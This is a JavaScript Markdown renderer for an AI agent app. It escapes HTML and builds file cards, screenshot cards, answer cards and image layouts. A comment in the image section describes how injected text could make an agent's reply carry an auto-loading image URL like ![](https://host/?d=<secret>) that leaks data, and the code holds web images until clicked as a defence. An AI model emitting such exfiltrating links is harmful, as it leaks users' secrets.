// Small, safe Markdown renderer in Argus's style (escapes all HTML first).
(function () {
  const esc = s => s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");

  // Dec 2026: a file Argus attached to its reply (reply_files.go): [name · size](/argus/file/<key>/<name>) is a card
  // that opens the file with this computer's app (app.js, OpenReplyFile). Only this computer's own route is a card.
  const FILE = /\[([^\]\n]+)\]\((\/argus\/file\/[0-9a-f]{16}\/[^\s)]+)\)/g;
  const FILELINE = /^\s*(\[[^\]\n]+\]\(\/argus\/file\/[0-9a-f]{16}\/[^\s)]+\)\s*)+$/;
  function fileCard(label, url, escaped) {
    const e = escaped ? (x => x) : esc;
    const i = label.lastIndexOf(" · "), name = i > 0 ? label.slice(0, i) : label, size = i > 0 ? label.slice(i + 3) : "";
    const plain = escaped ? name.replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&quot;/g, '"').replace(/&amp;/g, "&") : name;
    const ic = typeof FileIcons !== "undefined" && FileIcons.svg ? FileIcons.svg(plain, false) : "";
    return `<a class="achip k-file rfile" role="button" tabindex="0" data-file="${e(url)}" title="${e(name)}"><span class="ak">${ic}</span><span class="an">${e(name)}</span>${size ? `<span class="am">${e(size)}</span>` : ""}</a>`;
  }

  // Dec 2026: a computer's screen (pure_showscreen.go, show_screen): ::screen[title](/argus/img/<id>.png)(live url) is a
  // card with the screenshot (shown by this computer, never fetched from the web) and, with a live link, Watch live,
  // which opens it in Argus's own browser (app.js). Either part may be empty, not both.
  const SCREEN = /^\s*::screen\[([^\]\n]*)\]\((\/argus\/img\/[0-9a-f]{16}\.(?:png|jpe?g|gif|webp))?\)\((https?:\/\/[^\s)]+)?\)\s*$/;
  function screenCard(title, img, live) {
    const ic = typeof Lucide !== "undefined" && Lucide.svg ? Lucide.svg("monitor", "i sm") : "";
    const full = img ? `<button type="button" class="rsfull" title="Full screen" aria-label="Full screen">${typeof Lucide !== "undefined" && Lucide.svg ? Lucide.svg("maximize-2", "i sm") : "⤢"}</button>` : "";
    const head = `<div class="rshead"><span class="rsic">${ic}</span><span class="rstitle">${esc(title || "Screen")}</span>${live ? `<span class="rslivedot" aria-hidden="true"></span><button type="button" class="btn ghost xs rslive" data-live="${esc(live)}" title="${esc(live)}">Watch live</button>` : ""}${full}</div>`;
    const body = img ? `<img class="rsimg" loading="lazy" alt="${esc(title || "Screen")}" src="${esc(img)}">` : `<button type="button" class="rsempty rslive" data-live="${esc(live)}">${ic}<span>Live view</span></button>`;
    return `<figure class="rscreen">${head}${body}</figure>`;
  }

  function inline(s) {
    s = esc(s);
    // File cards are set aside like code so the emphasis and link passes below never reach a file's name.
    const cards = [];
    s = s.replace(FILE, (_, t, u) => { cards.push(fileCard(t, u, true)); return "\u0001" + (cards.length - 1) + "\u0001"; });
    const codes = [];
    s = s.replace(/`([^`]+)`/g, (_, c) => { codes.push(c); return "\u0000" + (codes.length - 1) + "\u0000"; });
    s = s.replace(/!\[([^\]]*)\]\((https?:\/\/[^\s)]+)\)/g, (_, t, u) => `<a data-href="${u}">${t || "picture"}</a>`);
    s = s.replace(/\[([^\]]+)\]\((https?:\/\/[^\s)]+)\)/g, (_, t, u) => `<a data-href="${u}">${t}</a>`);
    s = s.replace(/(^|[\s(])(https?:\/\/[^\s<)]+)/g, (_, p, u) => `${p}<a data-href="${u}">${u}</a>`);
    s = s.replace(/\*\*([^*]+)\*\*/g, "<strong>$1</strong>");
    s = s.replace(/(^|[^*\w])\*([^*\n]+)\*(?!\w)/g, "$1<em>$2</em>");
    s = s.replace(/\u0000(\d+)\u0000/g, (_, i) => `<code>${codes[+i]}</code>`);
    s = s.replace(/\u0001(\d+)\u0001/g, (_, i) => cards[+i]);
    return s;
  }

  // ---------- v0.17.1 rich replies ----------
  // W2: /csvkit/chart/<id>.png is a chart csv_report drew on this computer (asset server).
  const IMG = /!\[([^\]]*)\]\((https:\/\/[^\s)]+|\/csvkit\/chart\/[0-9a-f]{16}\.(?:png|svg)|\/argus\/img\/[0-9a-f]{16}\.(?:png|jpe?g|gif|webp|svg))\)/g;
  const IMGLINE = /^\s*(!\[[^\]]*\]\((https:\/\/[^\s)]+|\/csvkit\/chart\/[0-9a-f]{16}\.(?:png|svg)|\/argus\/img\/[0-9a-f]{16}\.(?:png|jpe?g|gif|webp|svg))\)\s*)+$/;
  const FLOW = /^\*\*([^*]+)\*\*\s*[:.\u2014\u2013-]?\s*(.*)$/;
  // Low-data mode: no pictures or diagrams (they stay as text); MD.opts can switch parts off.
  const opts = { images: true, diagrams: true, flow: true };
  const lean = () => { try { return typeof S !== "undefined" && S && S.prefs && !!S.prefs.low_data; } catch (e) { return false; } };
  const rich = k => opts[k] !== false && (k === "flow" || !lean());
  // A picture from the web is not fetched until the user asks for it. Model output can carry text from any page or
  // file the agent read, so an auto-loading ![](https://host/?d=<secret>) would send data to that host with no click.
  // Pictures served by this computer (charts, /argus/img) load at once; a web one shows a placeholder, and a click
  // on it loads every web picture in that reply (bubbles.js). Diagrams go to mermaid.ink the same way.
  const HELD = "data:image/svg+xml," + encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="320" height="180" viewBox="0 0 320 180"><rect width="320" height="180" fill="#8882"/><text x="160" y="96" font-family="sans-serif" font-size="15" fill="#888" text-anchor="middle">Click to load picture</text></svg>');
  const remote = u => /^https?:\/\//i.test(u);
  const hostOf = u => { try { return new URL(u).host; } catch (e) { return "the web"; } };
  function imgTag(url, alt) {
    if (!remote(url)) return `<img loading="lazy" referrerpolicy="no-referrer" alt="${esc(alt)}" src="${esc(url)}">`;
    const t = esc("Picture from " + hostOf(url) + ". Click to load.");
    return `<img class="rext" loading="lazy" referrerpolicy="no-referrer" alt="${esc(alt)}" title="${t}" data-src="${esc(url)}" src="${HELD}">`;
  }
  // loadHeld(root): swap every held web picture under root for the real one.
  function loadHeld(root) {
    (root && root.querySelectorAll ? [...root.querySelectorAll("img.rext[data-src]")] : []).forEach(im => {
      im.src = im.dataset.src; im.removeAttribute("data-src"); im.classList.remove("rext"); im.removeAttribute("title");
    });
  }
  const b64 = t => { try { return btoa(unescape(encodeURIComponent(t))).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, ""); } catch (e) { return ""; } };

  // Follow-ups (mobile ReplyParts): "<<follow-ups: a | b | c>>" at the end of a reply becomes
  // pills; a half-typed marker is hidden while it streams. Tolerant of one or two brackets.
  const FU = /<{1,2}[\s\/(\[]*follow[\s_-]?ups?\s*:([\s\S]*?)([)\]]?\s*>{1,3}|$)/i;
  function splitFollowups(src, final) {
    let text = String(src || ""), list = [];
    const m = FU.exec(text);
    if (m && (m[2] || (final && m[1].includes("|")))) {
      list = m[1].split("|").map(x => x.trim().replace(/^["'\-•\s<>/]+|["'\-•\s<>/]+$/g, "")).filter(Boolean).slice(0, 3);
      text = text.slice(0, m.index);
    } else if (m) text = text.slice(0, m.index);
    const tail = /<{1,2}\s*\/?\s*(f(o(l(l(o(w[\s_-]?(u(ps?)?)?)?)?)?)?)?)?\s*$/i.exec(text);
    if (tail && tail[0].length < 20) text = text.slice(0, tail.index);
    return { text: text.replace(/\s+$/, ""), followups: list };
  }

  function render(src) {
    const lines = src.replace(/\r/g, "").split("\n");
    let out = [], i = 0;
    while (i < lines.length) {
      let l = lines[i];
      const fence = l.match(/^\s*```\s*([\w+#.-]*)/);
      if (fence) {
        const buf = []; i++;
        while (i < lines.length && !/^\s*```/.test(lines[i])) buf.push(lines[i++]);
        i++;
        const lang = (fence[1] || "").toLowerCase();
        const copyIc = typeof Lucide !== "undefined" && Lucide.svg ? Lucide.svg("copy", "i sm") : '<svg class="i sm lc" viewBox="0 0 24 24" aria-hidden="true"><path d="M10 8h10a2 2 0 0 1 2 2v10a2 2 0 0 1 -2 2h-10a2 2 0 0 1 -2 -2v-10a2 2 0 0 1 2 -2z"/><path d="M4 16c-1.1 0-2-.9-2-2V4c0-1.1.9-2 2-2h10c1.1 0 2 .9 2 2"/></svg>';
        const codeIc = typeof Lucide !== "undefined" && Lucide.svg ? Lucide.svg("code", "i sm") : '<svg class="i sm lc" viewBox="0 0 24 24" aria-hidden="true"><path d="m16 18 6-6-6-6"/><path d="m8 6-6 6 6 6"/></svg>';
        if (lang === "mermaid" && rich("diagrams") && buf.join("").trim()) {
          // v0.17.1 inline diagram (mobile v0.24.9): drawn by mermaid.ink, the source one click away.
          out.push(`<div class="code diagram"><div class="bar"><span class="label">diagram</span><button type="button" class="copy" title="Copy diagram source" aria-label="Copy diagram source">${copyIc}</button><button type="button" class="dsrc" title="Show source" aria-label="Show source">${codeIc}</button></div><div class="dimg">${imgTag("https://mermaid.ink/svg/" + b64(buf.join("\n")), "Diagram")}</div><pre>${esc(buf.join("\n"))}</pre></div>`);
          continue;
        }
        out.push(`<div class="code"><div class="bar"><span class="label">${esc(fence[1] || "code")}</span><button type="button" class="copy" title="Copy code" aria-label="Copy code">${copyIc}</button></div><pre>${esc(buf.join("\n"))}</pre></div>`);
        continue;
      }
      if (/^\s*$/.test(l)) { i++; continue; }
      const sc = SCREEN.exec(l);
      if (sc && (sc[2] || sc[3])) { out.push(screenCard(sc[1], sc[2] || "", sc[3] || "")); i++; continue; }
      if (FILELINE.test(l)) {
        const cards = [];
        while (i < lines.length && FILELINE.test(lines[i])) { for (const m of lines[i].matchAll(FILE)) cards.push(fileCard(m[1], m[2])); i++; }
        out.push(`<div class="rfiles">${cards.join("")}</div>`);
        continue;
      }
      if (IMGLINE.test(l) && rich("images")) {
        // v0.17.1 pictures (mobile v0.24.9): one beside the paragraph after it, 2-3 side by side, 4+ as a deck.
        const pics = [];
        while (i < lines.length && IMGLINE.test(lines[i])) { for (const m of lines[i].matchAll(IMG)) pics.push({ alt: m[1], url: m[2] }); i++; }
        const tag = p => imgTag(p.url, p.alt);
        const next = lines[i];
        if (pics.length === 1 && next && next.trim() && !/^\s*(```|#{1,6}\s|>|[-*•]\s|\d+[.)]\s|\||!\[)/.test(next)) {
          const buf = [];
          while (i < lines.length && lines[i].trim() && !/^\s*(```|#{1,6}\s|>|[-*•]\s|\d+[.)]\s|\||!\[)/.test(lines[i])) buf.push(lines[i++]);
          out.push(`<div class="rside">${tag(pics[0])}<p>${buf.map(inline).join("<br>")}</p></div>`);
        } else if (pics.length === 1) out.push(`<figure class="rimg">${tag(pics[0])}</figure>`);
        else if (pics.length <= 3) out.push(`<div class="rgroup" style="--n:${pics.length}">${pics.map(tag).join("")}</div>`);
        else out.push(`<div class="deck" data-i="0">${pics.map((p, k) => `<div class="dcard" data-o="${Math.min(k, 3)}">${tag(p)}</div>`).join("")}<button class="dnav prev" aria-label="Previous picture">‹</button><button class="dnav next" aria-label="Next picture">›</button><span class="dcount">1 / ${pics.length}</span></div>`);
        continue;
      }
      let h = l.match(/^(#{1,6})\s+(.*)/);
      if (h) { const n = Math.min(h[1].length, 3); out.push(`<h${n}>${inline(h[2])}</h${n}>`); i++; continue; }
      if (/^\s*(---|\*\*\*)\s*$/.test(l)) { out.push("<hr>"); i++; continue; }
      if (/^\s*>/.test(l)) {
        const buf = [];
        while (i < lines.length && /^\s*>/.test(lines[i])) buf.push(lines[i++].replace(/^\s*>\s?/, ""));
        out.push(`<blockquote>${inline(buf.join(" "))}</blockquote>`); continue;
      }
      if (/^\s*\|.*\|\s*$/.test(l) && i + 1 < lines.length && /^\s*\|[\s:|-]+\|\s*$/.test(lines[i + 1])) {
        const cells = r => r.trim().replace(/^\||\|$/g, "").split("|").map(c => inline(c.trim()));
        let t = "<table><tr>" + cells(l).map(c => `<th>${c}</th>`).join("") + "</tr>";
        i += 2;
        while (i < lines.length && /^\s*\|.*\|\s*$/.test(lines[i])) t += "<tr>" + cells(lines[i++]).map(c => `<td>${c}</td>`).join("") + "</tr>";
        out.push(`<div class="tbl">${t}</table></div>`); continue;
      }
      if (/^\s*([-*•])\s+/.test(l) || /^\s*\d+[.)]\s+/.test(l)) {
        const ordered = /^\s*\d+[.)]\s+/.test(l), tag = ordered ? "ol" : "ul", items = [];
        while (i < lines.length && (ordered ? /^\s*\d+[.)]\s+/ : /^\s*([-*•])\s+/).test(lines[i])) {
          items.push(lines[i].replace(/^\s*([-*•]|\d+[.)])\s+/, "")); i++;
          while (i < lines.length && /^\s{2,}\S/.test(lines[i]) && !/^\s*([-*•]|\d+[.)])\s+/.test(lines[i])) items[items.length - 1] += " " + lines[i++].trim();
        }
        // v0.17.1 step-flow (mobile v0.24.9): a numbered list whose items all start with a **bold title**.
        if (ordered && items.length >= 2 && rich("flow") && items.every(x => FLOW.test(x))) {
          out.push(`<ol class="flow">${items.map((x, k) => { const m = x.match(FLOW); return `<li><span class="fdot">${k + 1}</span><span class="ftitle">${inline(m[1])}</span>${m[2].trim() ? `<span class="fdesc">${inline(m[2].trim())}</span>` : ""}</li>`; }).join("")}</ol>`);
          continue;
        }
        out.push(`<${tag}>${items.map(x => `<li>${inline(x)}</li>`).join("")}</${tag}>`); continue;
      }
      const buf = [];
      while (i < lines.length && lines[i].trim() && !/^\s*(```|#{1,6}\s|>|[-*•]\s|\d+[.)]\s|\|)/.test(lines[i])) buf.push(lines[i++]);
      if (!buf.length) { buf.push(lines[i++]); }
      out.push(`<p>${buf.map(inline).join("<br>")}</p>`);
    }
    return out.join("");
  }

  // ---------- v0.4.1 answer cards ----------
  // The model puts long material in ":::card Title" ... ":::" blocks. answer() pulls them
  // out of the reply; the app shows each as a card above the short answer.
  const OPEN = /^\s*:::\s*card\b[:\s]*(.*)$/i, CLOSE = /^\s*:::\s*$/, FENCE = /^\s*```/;
  const cleanTitle = t => String(t || "").replace(/^#+\s*/, "").replace(/\*\*|__|`/g, "").replace(/^["']|["']$/g, "").trim().slice(0, 90);

  function parseCards(src, final) {
    const lines = src.replace(/\r/g, "").split("\n");
    const cards = [], rest = [];
    // 0.24.4: parts keep the reply's own order: words that lead into a card ("Here's your list:")
    // stay above it, words after it below.
    const parts = [];
    let txt = null;
    let cur = null, fence = false;
    for (const l of lines) {
      if (!cur) {
        const m = !fence && l.match(OPEN);
        if (m) { cur = { title: cleanTitle(m[1]) || "Details", lines: [], closed: false }; cards.push(cur); parts.push({ card: cur }); txt = null; continue; }
        if (FENCE.test(l)) fence = !fence;
        if (!fence && CLOSE.test(l)) continue; // a stray closer
        rest.push(l);
        if (!txt) { txt = { lines: [] }; parts.push(txt); }
        txt.lines.push(l);
      } else {
        if (FENCE.test(l)) fence = !fence;
        if (!fence && CLOSE.test(l)) { cur.closed = true; cur = null; continue; }
        // "::: The 59 GB cache is the monster": the closer and the next words on one line.
        const cm = !fence && l.match(/^\s*:::\s+(?!card\b)(\S.*)$/i);
        if (cm) { cur.closed = true; cur = null; rest.push(cm[1]); txt = { lines: [cm[1]] }; parts.push(txt); continue; }
        cur.lines.push(l);
      }
    }
    if (!final) {
      // Hide a marker that is still arriving (":", "::", ":::ca").
      const partial = /^\s*:{1,3}\s*(c(a(r(d)?)?)?)?\s*$/i;
      const tail = cur ? cur.lines : rest;
      if (tail.length && partial.test(tail[tail.length - 1])) { tail.pop(); if (!cur && txt) txt.lines.pop(); }
    }
    const done = c => ({ title: c.title, body: c.lines.join("\n").replace(/^\s*\n|\s+$/g, ""), live: !c.closed && !final });
    const out = [];
    const order = [];
    for (const p of parts) {
      if (p.card) { const c = done(p.card); if (c.body || c.live) { order.push({ card: out.length }); out.push(c); } }
      else { const t = p.lines.join("\n").trim(); if (t) order.push({ text: t }); }
    }
    return { cards: out, rest: rest.join("\n").trim(), parts: order };
  }

  // Top-level blocks of a reply (paragraph, list, quote, heading, table, code).
  function blocks(src) {
    const lines = src.replace(/\r/g, "").split("\n"), out = [];
    const isTable = i => /^\s*\|.*\|\s*$/.test(lines[i]) && i + 1 < lines.length && /^\s*\|[\s:|-]+\|\s*$/.test(lines[i + 1]);
    let i = 0;
    while (i < lines.length) {
      const l = lines[i];
      if (/^\s*$/.test(l)) { i++; continue; }
      const s = i;
      if (FENCE.test(l)) {
        i++; while (i < lines.length && !FENCE.test(lines[i])) i++; i++;
        out.push({ type: "code", text: lines.slice(s, i).join("\n"), lang: (l.match(/```\s*([\w+#.-]*)/) || [])[1] || "" }); continue;
      }
      if (/^#{1,6}\s/.test(l)) { out.push({ type: "heading", text: l, title: cleanTitle(l) }); i++; continue; }
      if (isTable(i)) {
        i += 2; while (i < lines.length && /^\s*\|.*\|\s*$/.test(lines[i])) i++;
        out.push({ type: "table", text: lines.slice(s, i).join("\n") }); continue;
      }
      const type = /^\s*([-*•]|\d+[.)])\s+/.test(l) ? "list" : /^\s*>/.test(l) ? "quote" : "p";
      i++;
      while (i < lines.length && lines[i].trim() && !FENCE.test(lines[i]) && !/^#{1,6}\s/.test(lines[i]) && !isTable(i)) i++;
      out.push({ type, text: lines.slice(s, i).join("\n") });
    }
    return out;
  }

  // closing is a reply's final paragraph that reads as its conclusion: a plain paragraph short enough to read at a
  // glance (a question, an offer, or the one-line bottom line). Lists, tables, code and long paragraphs stay detail.
  const CLOSE_MAX = 600;
  function closing(b) {
    return !!b && b.type === "p" && b.text.length <= CLOSE_MAX && !IMGLINE.test(b.text.split("\n")[0]);
  }

  // liftClosing: a reply that ends inside a card ("…Want me to dig into any file next?" as the card's last
  // paragraph) gets that paragraph moved below the card, where it shows without expanding anything.
  function liftClosing(p) {
    if (!p.cards.length || !p.parts.length) return p;
    const lastPart = p.parts[p.parts.length - 1];
    if (lastPart.card == null) return p;
    const c = p.cards[lastPart.card];
    if (!c || c.live) return p;
    const bl = blocks(c.body);
    if (bl.length < 2 || !closing(bl[bl.length - 1])) return p;
    const end = bl[bl.length - 1].text;
    c.body = bl.slice(0, -1).map(b => b.text).join("\n\n");
    p.parts.push({ text: end });
    p.rest = (p.rest ? p.rest + "\n\n" : "") + end;
    return p;
  }

  // Fallback when the model ignored the card format: a long reply (or one with a table)
  // keeps its opening as the short answer and the rest goes into one card.
  function autoFold(src) {
    const text = src.trim();
    const bl = blocks(text);
    const nlines = text.split("\n").filter(x => x.trim()).length;
    if (!(text.length > 900 || nlines > 14 || bl.some(b => b.type === "table"))) return null;
    const big = b => b.type === "table" || b.type === "heading" || b.type === "code";
    let k = 0, len = 0;
    while (k < bl.length && !big(bl[k])) { len += bl[k].text.length; k++; }
    let lead;
    if (k > 0 && k < bl.length && len <= 600) lead = bl.slice(0, k);  // text before the first table/heading
    else lead = bl[0] && bl[0].type === "p" ? [bl[0]] : [];           // just the first paragraph
    let moved = bl.slice(lead.length);
    // The closing words stay with the short answer, out of the card (the owner, 9 Dec 2026: the final summary and
    // "Want me to dig into any specific file next?" sat at the bottom of the box, so reading the answer meant expanding it).
    let tail = [];
    const last = moved[moved.length - 1];
    if (moved.length > 1 && closing(last)) { tail = [last]; moved = moved.slice(0, -1); }
    if (!moved.length) return null;
    // v0.19.15: a picture on its own (the chart of a CSV report) stays with the short answer, shown
    // whole, instead of being folded into the card below a table where only its top shows.
    const solo = b => b.type === "p" && IMGLINE.test(b.text.split("\n")[0]) && (b.text.split("\n")[0].match(IMG) || []).length === 1;
    const pics = moved.filter(solo);
    if (pics.length) { moved = moved.filter(b => !solo(b)); tail = pics.concat(tail); }
    if (!moved.length) return null;
    let title = "";
    if (moved[0].type === "heading") { title = moved[0].title; moved = moved.slice(1); }
    if (!title) { const hd = moved.find(b => b.type === "heading"); if (hd) title = hd.title; }
    if (!title && moved.length === 1 && moved[0].type === "code") title = moved[0].lang ? "Code · " + moved[0].lang : "Code";
    if (!moved.length) return null;
    const join = bs => bs.map(b => b.text).join("\n\n");
    const parts = [];
    if (lead.length) parts.push({ text: join(lead) });
    parts.push({ card: 0 });
    if (tail.length) parts.push({ text: join(tail) });
    return {
      cards: [{ title: title || "Details", body: join(moved), live: false, auto: true }],
      rest: join(lead.concat(tail)),
      parts,
    };
  }

  // answer(src, {fold, final}) -> {cards: [{title, body, live}], rest}
  function answer(src, o = {}) {
    src = String(src || "");
    if (!o.fold) {
      // Cards off: show the blocks inline, the title as a bold line.
      const lines = src.replace(/\r/g, "").split("\n"), out = [];
      let fence = false;
      for (const l of lines) {
        if (FENCE.test(l)) fence = !fence;
        const m = !fence && l.match(OPEN);
        if (m) { out.push(`**${cleanTitle(m[1]) || "Details"}**`, ""); continue; }
        if (!fence && CLOSE.test(l)) continue;
        out.push(l);
      }
      return { cards: [], rest: out.join("\n") };
    }
    const p = parseCards(src, o.final);
    if (!p.cards.length && o.final) return autoFold(src) || p;
    return o.final ? liftClosing(p) : p;
  }

  window.MD = { render, esc, answer, blocks, splitFollowups, opts, closing, loadHeld };
})();
